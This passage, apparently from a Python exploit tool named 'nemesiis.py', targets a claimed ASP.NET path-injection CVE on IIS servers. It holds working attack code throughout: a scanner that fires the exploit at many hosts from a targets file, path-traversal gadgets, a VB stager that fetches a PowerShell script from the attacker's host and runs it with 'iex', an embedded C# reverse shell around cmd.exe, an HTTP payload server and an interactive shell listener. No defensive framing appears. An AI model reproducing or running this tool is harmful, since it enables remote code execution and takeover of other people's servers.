        LOG.info("injectable target(s): %s", ", ".join(injectable))
    if executable:
        LOG.info("executable target(s), output discarded: %s",
                 ", ".join(executable))
    if injectable or executable:
        return 0
    LOG.error("no injectable target found")
    return 1


# --------------------------------------------------------------------------- #
# Multi-target scanning
# --------------------------------------------------------------------------- #

@dataclasses.dataclass
class ScanResult:
    """Outcome of scanning one target."""

    host: str
    port: int
    status: str
    page: str
    output: str
    exit_code: int


def _load_targets(path: str) -> List[str]:
    """Load target specifications from a file, one per line."""
    targets = []
    with open(path, "r") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                targets.append(line)
    return targets


def scan(target_specs: Sequence[str],
         pages: Sequence[str],
         command: str,
         requested_channel: Optional[CommandChannel],
         max_url_length: int,
         attempts: int,
         timeout: float,
         rng: random.Random,
         encoding: str,
         verbose: bool,
         max_query_length: int = DEFAULT_MAX_QUERY_LENGTH,
         gadgets: Sequence[TraversalGadget] = (TraversalGadget.TRIPLE_DOT,),
         mode: ExploitMode = ExploitMode.VBPAGE,
         winsxs_dirs: Sequence[str] = (),
         depth: int = DEFAULT_WEBROOT_DEPTH,
         proxy: Optional[ProxyConfig] = None,
         use_flush: bool = False,
         output_json: bool = False,
         custom_vb: Optional[str] = None,
         ) -> int:
    """Run the exploit against multiple targets and report results."""
    results: List[ScanResult] = []
    any_success = False

    for spec in target_specs:
        try:
            target = parse_target(spec)
        except TargetError as exc:
            LOG.warning("skipping %s: %s", spec, exc)
            results.append(ScanResult(spec, 0, "invalid", "", "", 2))
            continue

        LOG.info("scanning %s://%s:%d", target.scheme, target.host,
                 target.port)

        old_stdout = sys.stdout
        capture = io.StringIO()
        sys.stdout = capture
        try:
            exit_code = exploit(
                target, pages, command, requested_channel, max_url_length,
                attempts, timeout, rng, encoding, verbose, max_query_length,
                gadgets, mode, winsxs_dirs, depth, proxy, use_flush,
                custom_vb=custom_vb)
        except Exception as exc:
            LOG.warning("%s: %s", spec, exc)
            exit_code = 1
        finally:
            sys.stdout = old_stdout
        output = capture.getvalue()

        if exit_code == 0:
            status = "exploited"
            any_success = True
        elif exit_code == 3:
            status = "executed"
            any_success = True
        else:
            status = "failed"

        results.append(ScanResult(
            target.host, target.port, status, "", output.strip(), exit_code))

    if output_json:
        rows = []
        for r in results:
            rows.append({
                "host": r.host, "port": r.port, "status": r.status,
                "exit_code": r.exit_code,
                "output": r.output[:500] if r.output else "",
            })
        sys.stdout.write(json.dumps(rows, indent=2) + "\n")
    else:
        width = max([len(r.host) for r in results] + [4])
        sys.stdout.write("%-*s  %-5s  %-10s  %s\n"
                         % (width, "HOST", "PORT", "STATUS", "OUTPUT"))
        for r in results:
            first_line = (r.output.split("\n")[0][:60]
                          if r.output else "")
            sys.stdout.write("%-*s  %-5d  %-10s  %s\n"
                             % (width, r.host, r.port, r.status, first_line))

    return 0 if any_success else 1


# --------------------------------------------------------------------------- #
# Integrated reverse shell
# --------------------------------------------------------------------------- #

REVSHELL_CSHARP = (
    "using System;using System.Net.Sockets;using System.Diagnostics;"
    "using System.IO;using System.Threading;"
    "public class R{"
    "public static void M(string h,int p){"
    "while(true){try{"
    "var c=new TcpClient(h,p);var s=c.GetStream();"
    "var pi=new ProcessStartInfo(\"cmd.exe\"){"
    "UseShellExecute=false,RedirectStandardInput=true,"
    "RedirectStandardOutput=true,RedirectStandardError=true,"
    "CreateNoWindow=true};"
    "var pr=Process.Start(pi);"
    "new Thread(()=>{var b=new byte[4096];int n;"
    "try{while((n=s.Read(b,0,b.Length))>0){"
    "pr.StandardInput.Write(System.Text.Encoding.ASCII.GetString(b,0,n));"
    "pr.StandardInput.Flush();}}catch{}}).Start();"
    "new Thread(()=>{var b=new byte[4096];int n;"
    "try{while((n=pr.StandardOutput.BaseStream.Read(b,0,b.Length))>0){"
    "s.Write(b,0,n);s.Flush();}}catch{}}).Start();"
    "new Thread(()=>{var b=new byte[4096];int n;"
    "try{while((n=pr.StandardError.BaseStream.Read(b,0,b.Length))>0){"
    "s.Write(b,0,n);s.Flush();}}catch{}}).Start();"
    "pr.WaitForExit();c.Close();"
    "}catch{}Thread.Sleep(new Random().Next(3000,10000));}}"
    "}"
)

REVSHELL_PS1_TEMPLATE = (
    "$ErrorActionPreference='SilentlyContinue'\n"
    "Add-Type -TypeDefinition @\"\n"
    + REVSHELL_CSHARP + "\n"
    "\"@\n"
    "[R]::M('%%LHOST%%',%%LPORT%%)\n"
)


def _build_revshell_ps1(lhost: str, lport: int) -> bytes:
    ps = REVSHELL_PS1_TEMPLATE.replace("%%LHOST%%", lhost)
    ps = ps.replace("%%LPORT%%", str(lport))
    return ps.encode("utf-8")


def _build_revshell_stager_vb(lhost: str, stager_port: int) -> str:
    return (
        'CreateObject("WScript.Shell").Run('
        'String.Concat("powershell -ep b iex(irm http"'
        ",Chr(58),Chr(47),Chr(47),"
        '"' + lhost + '"'
        ",Chr(58),"
        '"' + str(stager_port) + '"'
        ",Chr(47),"
        '"r.ps1)"'
        "),0,False)"
    )


def _detect_lhost(target_host: str, target_port: int) -> Optional[str]:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect((target_host, target_port))
        addr = s.getsockname()[0]
        s.close()
        return addr
    except Exception:
        return None


class _StagerHandler(http.server.BaseHTTPRequestHandler):
    payload_bytes: bytes = b""
    download_event: Optional[threading.Event] = None

    def do_GET(self):
        if self.path in ("/r.ps1", "/r.ps1/"):
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(self.payload_bytes)))
            self.end_headers()
            self.wfile.write(self.payload_bytes)
            if self.download_event:
                self.download_event.set()
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format, *a):
        LOG.debug("stager HTTP: " + format, *a)


class _StagerServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def _start_stager_server(lhost: str, port: int, payload: bytes,
                         download_event: threading.Event,
                         ) -> _StagerServer:
    _StagerHandler.payload_bytes = payload
    _StagerHandler.download_event = download_event
    srv = _StagerServer((lhost, port), _StagerHandler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv


def _interactive_shell(conn: socket.socket) -> None:
    LOG.info("reverse shell connected")
    sys.stdout.write("\n")
    sys.stdout.flush()

    def _reader():
        while True:
            try:
                data = conn.recv(65536)
                if not data:
                    LOG.info("reverse shell: connection closed by target")
                    break
                sys.stdout.buffer.write(data)
                sys.stdout.buffer.flush()
            except (OSError, ConnectionError):
                break

    reader_thread = threading.Thread(target=_reader, daemon=True)
    reader_thread.start()

    try:
        while True:
            line = sys.stdin.readline()
            if not line:
                break
            if line.strip().lower() == "exit":
                conn.sendall(b"exit\n")
                break
            conn.sendall(line.encode("utf-8", errors="replace"))
    except KeyboardInterrupt:
        pass
    finally:
        try:
            conn.close()
        except Exception:
            pass
    reader_thread.join(timeout=2)


def revshell(target: Target,
             pages: Sequence[str],
             max_url_length: int,
             attempts: int,
             timeout: float,
             rng: random.Random,
             encoding: str,
             verbose: bool,
             max_query_length: int = DEFAULT_MAX_QUERY_LENGTH,
             gadgets: Sequence[TraversalGadget] = (TraversalGadget.TRIPLE_DOT,),
             mode: ExploitMode = ExploitMode.AUTO,
             winsxs_dirs: Sequence[str] = (),
             depth: int = DEFAULT_WEBROOT_DEPTH,
             proxy: Optional[ProxyConfig] = None,
             lhost: Optional[str] = None,
             lport: int = 4444,
             stager_port: int = 0,
             shell_timeout: int = 120,
             ) -> int:
    if not lhost:
        lhost = _detect_lhost(target.host, target.port)
        if not lhost:
            LOG.error("cannot detect local IP; use --lhost")
            return 2
        LOG.info("detected local IP: %s", lhost)

    if stager_port == 0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("", 0))
        stager_port = s.getsockname()[1]
        s.close()
    LOG.info("stager port: %d, listener port: %d", stager_port, lport)

    stager_vb = _build_revshell_stager_vb(lhost, stager_port)
    LOG.info("stager VB: %s", stager_vb)

    ps1_payload = _build_revshell_ps1(lhost, lport)
    download_event = threading.Event()

    LOG.info("starting stager HTTP server on 0.0.0.0:%d (target downloads "
             "from %s:%d)", stager_port, lhost, stager_port)
    stager_srv = _start_stager_server("0.0.0.0", stager_port, ps1_payload,
                                      download_event)

    LOG.info("starting reverse shell listener on 0.0.0.0:%d (callback to "
             "%s:%d)", lport, lhost, lport)
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        listener.bind(("0.0.0.0", lport))
    except OSError as exc:
        LOG.error("cannot bind listener on %s:%d: %s", lhost, lport, exc)
        stager_srv.shutdown()
        return 2
    listener.listen(1)
    listener.settimeout(shell_timeout)

    LOG.info("firing exploit against %s://%s:%d",
             target.scheme, target.host, target.port)

    exit_code = exploit(target, pages, "whoami", None,
                        max_url_length, attempts, timeout, rng,
                        encoding, verbose, max_query_length,
                        gadgets=gadgets, mode=mode,
                        winsxs_dirs=winsxs_dirs, depth=depth,
                        proxy=proxy, use_flush=False,
                        custom_vb=stager_vb, compact=True)

    if exit_code not in (0, 3):
        LOG.error("exploit did not succeed (exit %d); no shell expected",
                  exit_code)
        stager_srv.shutdown()
        listener.close()
        return exit_code

    LOG.info("exploit delivered (exit %d); waiting for callback on %s:%d "
             "(timeout %ds)...", exit_code, lhost, lport, shell_timeout)

    if not download_event.wait(timeout=min(shell_timeout, 30)):
        LOG.warning("stager payload was not downloaded within 30s; "
                    "check that the target can reach %s:%d",
                    lhost, stager_port)
    else:
        LOG.info("stager payload downloaded by target")

    try:
        conn, addr = listener.accept()
    except socket.timeout:
        LOG.error("no reverse shell connection within %ds; "
                  "check firewall rules and that the target can reach "
                  "%s:%d", shell_timeout, lhost, lport)
        stager_srv.shutdown()
        listener.close()
        return 1
    finally:
        listener.close()

    LOG.info("reverse shell from %s:%d", addr[0], addr[1])
    _interactive_shell(conn)
    stager_srv.shutdown()
    return 0


# --------------------------------------------------------------------------- #
# Logging
# --------------------------------------------------------------------------- #

class _LogFormatter(logging.Formatter):
    """Render log records with a short, tool-style prefix."""

    PREFIXES = {
        logging.DEBUG: "[.]",
        logging.INFO: "[*]",
        logging.WARNING: "[!]",
        logging.ERROR: "[-]",
    }

    def format(self, record: logging.LogRecord) -> str:
        return "%s %s" % (self.PREFIXES.get(record.levelno, "[?]"),
                          record.getMessage())


def configure_logging(verbose: bool) -> None:
    handler = logging.StreamHandler(sys.stderr)
    handler.setFormatter(_LogFormatter())
    LOG.addHandler(handler)
    LOG.setLevel(logging.DEBUG if verbose else logging.INFO)
    LOG.propagate = False

# Command line interface
# --------------------------------------------------------------------------- #

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="nemesiis.py",
        description="Universal exploit for CVE-2026-142748 (ASP.NET path injection).",
        epilog="See README.md for detailed usage.",
    )
    parser.add_argument("-t", "--target",
                        help="target host or URL (http://host, https://host:port)")
    parser.add_argument("-T", "--targets-file",
                        help="file with one target per line for multi-target scan")
    parser.add_argument("-c", "--command", default="whoami",
                        help="command to execute (default: whoami)")
    parser.add_argument("-p", "--page",
                        help="VB page to compile, relative to the site root")
    parser.add_argument("--wordlist",
                        help="file with page names to try, one per line "
                             "(or 'built-in' for the extended built-in list)")
    parser.add_argument("--channel", choices=[channel.value for channel in CommandChannel],
                        help="command delivery channel (default: automatic)")
    parser.add_argument("--mode",
                        choices=[m.value for m in ExploitMode],
                        default="auto",
                        help="targeting mode: vbpage (known VB page in webroot), "
                             "winsxs (WinSxS aspnet_webadmin), auto (try both) "
                             "(default: auto)")
    parser.add_argument("--gadget",
                        choices=[g.value for g in TraversalGadget] + ["auto"],
                        default="auto",
                        help="traversal gadget: triple-dot (...->.. via "
                             "LegacyNormalizePath), dot-dot-space (..%%20 -> "
                             ".. via trailing space trim), auto (try both) "
                             "(default: auto)")
    parser.add_argument("--winsxs-dir", action="append", dest="winsxs_dirs",
                        help="explicit WinSxS directory name to target "
                             "(can be repeated; overrides built-in list)")
    parser.add_argument("--depth", type=int, default=DEFAULT_WEBROOT_DEPTH,
                        help="webroot depth below drive letter, e.g. 3 for "
                             "C:\\inetpub\\wwwroot (default: %(default)s)")
    parser.add_argument("--probe", action="store_true",
                        help="report which candidate pages/dirs are injectable")
    parser.add_argument("--max-url-length", type=int, default=DEFAULT_MAX_URL_LENGTH,
                        help="target's <httpRuntime maxUrlLength> (default: %(default)s)")
    parser.add_argument("--max-query-length", type=int,
                        default=DEFAULT_MAX_QUERY_LENGTH,
                        help="target's <httpRuntime maxQueryString> "
                             "(default: %(default)s)")
    parser.add_argument("--attempts", type=int, default=2,
                        help="attempts per page and channel (default: %(default)s)")
    parser.add_argument("--timeout", type=float, default=30.0,
                        help="socket timeout in seconds (default: %(default)s)")
    parser.add_argument("--seed", type=int,
                        help="seed the padding generator for reproducible requests")
    parser.add_argument("--no-shell", action="store_true",
                        help="do not prefix the command with 'cmd /c'")
    parser.add_argument("--encoding", default="auto",
                        help="decode command output with this code page (default: auto)")
    parser.add_argument("--proxy",
                        help="route requests through a proxy "
                             "(socks5://host:port or http://host:port)")
    parser.add_argument("--flush", action="store_true",
                        help="use the flush payload to extract output from "
                             "pages that throw after execution (exit code 3)")
    parser.add_argument("--vb-file", metavar="FILE",
                        help="inject custom VB code from FILE instead of "
                             "command execution (the code runs inside "
                             "'Shared Sub New' with 'Dim c=HttpContext.Current' "
                             "already defined)")
    parser.add_argument("--enumerate", action="store_true",
                        help="use IIS 8.3 short-name enumeration to discover "
                             "page names before exploitation")
    parser.add_argument("--json", action="store_true",
                        help="output results as JSON (useful with -T)")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="log request targets and per-attempt details")
    revshell_group = parser.add_argument_group("reverse shell")
    revshell_group.add_argument(
        "--revshell", action="store_true",
        help="integrated reverse shell: starts an HTTP stager + TCP "
             "listener, fires the exploit, and drops into an interactive "
             "shell (no separate files or manual setup needed)")
    revshell_group.add_argument(
        "--lhost",
        help="attacker IP for reverse shell callback (default: auto-detect)")
    revshell_group.add_argument(
        "--lport", type=int, default=4444,
        help="reverse shell listener port (default: %(default)s)")
    revshell_group.add_argument(
        "--stager-port", type=int, default=0,
        help="HTTP port for PS1 stager delivery (default: random available)")
    revshell_group.add_argument(
        "--shell-timeout", type=int, default=120,
        help="seconds to wait for reverse shell callback (default: %(default)s)")
    return parser


def main(argv: Optional[Sequence[str]] = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)

    if not args.target and not args.targets_file:
        parser.error("--target or --targets-file is required")
    if args.attempts < 1:
        parser.error("--attempts must be at least 1")
    if args.max_url_length <= MIN_PADDING + 1:
        parser.error("--max-url-length must be greater than %d" % (MIN_PADDING + 1))
    if args.max_query_length < 2:
        parser.error("--max-query-length must be at least 2")

    configure_logging(args.verbose)

    proxy = None
    if args.proxy:
        try:
            proxy = parse_proxy(args.proxy)
        except TargetError as exc:
            LOG.error("%s", exc)
            return 2
        LOG.info("using proxy %s://%s:%d", proxy.scheme, proxy.host,
                 proxy.port)

    # -- Custom VB payload --
    custom_vb = None
    if args.vb_file:
        try:
            with open(args.vb_file, "r") as fh:
                custom_vb = fh.read()
        except OSError as exc:
            LOG.error("cannot read VB file: %s", exc)
            return 2
        if not custom_vb.strip():
            LOG.error("VB file is empty: %s", args.vb_file)
            return 2
        vb_problem = validate_custom_vb(custom_vb)
        if vb_problem:
            LOG.error("custom VB code contains unsafe characters: %s",
                      vb_problem)
            return 2
        payload_test = build_vb_custom_payload(custom_vb)
        if len(payload_test) > MAX_PADDING:
            LOG.error("custom VB payload is %d characters, exceeds the "
                      "%d-character padding window; shorten the code",
                      len(payload_test), MAX_PADDING)
            return 2
        LOG.info("using custom VB payload from %s (%d chars -> %d in payload)",
                 args.vb_file, len(custom_vb.strip()), len(payload_test))

    command = with_shell(args.command, use_shell=not args.no_shell)
    requested_channel = CommandChannel(args.channel) if args.channel else None
    if custom_vb is None and requested_channel is CommandChannel.INLINE \
            and not can_use_inline(command):
        LOG.error("the inline channel cannot carry %r: commands containing any "
                  "of %s must use the query or header channel",
                  command, "".join(sorted(INLINE_FORBIDDEN_CHARS)))
        return 2

    if args.page:
        pages = [args.page]
    elif args.wordlist:
        if args.wordlist == "built-in":
            pages = list(EXTENDED_PAGE_CANDIDATES)
            LOG.info("using built-in extended wordlist (%d entries)",
                     len(pages))
        else:
            try:
                with open(args.wordlist, "r") as fh:
                    pages = [line.strip() for line in fh
                             if line.strip() and not line.startswith("#")]
            except OSError as exc:
                LOG.error("cannot read wordlist: %s", exc)
                return 2
            LOG.info("loaded %d page(s) from %s", len(pages), args.wordlist)
    else:
        pages = list(DEFAULT_PAGE_CANDIDATES)

    rng = random.Random(args.seed)

    mode = ExploitMode(args.mode)
    if args.gadget == "auto":
        gadgets = list(TraversalGadget)
    else:
        gadgets = [TraversalGadget(args.gadget)]
    winsxs_dirs = args.winsxs_dirs or []
    depth = args.depth

    # -- Multi-target scan mode --
    if args.targets_file:
        try:
            target_specs = _load_targets(args.targets_file)
        except OSError as exc:
            LOG.error("cannot read targets file: %s", exc)
            return 2
        if not target_specs:
            LOG.error("no targets found in %s", args.targets_file)
            return 2
        LOG.info("scanning %d target(s) from %s", len(target_specs),
                 args.targets_file)
        return scan(target_specs, pages, command, requested_channel,
                    args.max_url_length, args.attempts, args.timeout, rng,
                    args.encoding, args.verbose, args.max_query_length,
                    gadgets, mode, winsxs_dirs, depth, proxy, args.flush,
                    args.json, custom_vb=custom_vb)

    # -- Single target --
    try:
        target = parse_target(args.target)
    except TargetError as exc:
        LOG.error("%s", exc)
        return 2

    LOG.info("target %s://%s:%d", target.scheme, target.host, target.port)

    # -- IIS 8.3 short-name enumeration --
    if args.enumerate:
        LOG.info("running IIS 8.3 short-name enumeration")
        shortnames = enumerate_shortnames(target, args.timeout, proxy=proxy)
        if shortnames:
            hints = shortnames_to_page_hints(shortnames)
            LOG.info("short-name hints: %s", ", ".join(hints))
            # Prepend discovered pages to the page list (deduped)
            seen = set(pages)
            for hint in hints:
                if hint not in seen:
                    pages.insert(0, hint)
                    seen.add(hint)
            LOG.info("page list expanded to %d entries", len(pages))
        else:
            LOG.info("no short names discovered; using existing page list")

    if args.probe:
        return probe(target, pages, args.max_url_length, args.timeout, rng,
                     args.encoding, args.verbose, gadgets=gadgets, mode=mode,
                     winsxs_dirs=winsxs_dirs, depth=depth, proxy=proxy)

    if args.revshell:
        return revshell(target, pages, args.max_url_length, args.attempts,
                        args.timeout, rng, args.encoding, args.verbose,
                        args.max_query_length, gadgets=gadgets, mode=mode,
                        winsxs_dirs=winsxs_dirs, depth=depth, proxy=proxy,
                        lhost=args.lhost, lport=args.lport,
                        stager_port=args.stager_port,
                        shell_timeout=args.shell_timeout)

    return exploit(target, pages, command, requested_channel,
                   args.max_url_length, args.attempts, args.timeout, rng,
                   args.encoding, args.verbose, args.max_query_length,
                   gadgets=gadgets, mode=mode, winsxs_dirs=winsxs_dirs,
                   depth=depth, proxy=proxy, use_flush=args.flush,
                   custom_vb=custom_vb)


if __name__ == "__main__":
    sys.exit(main())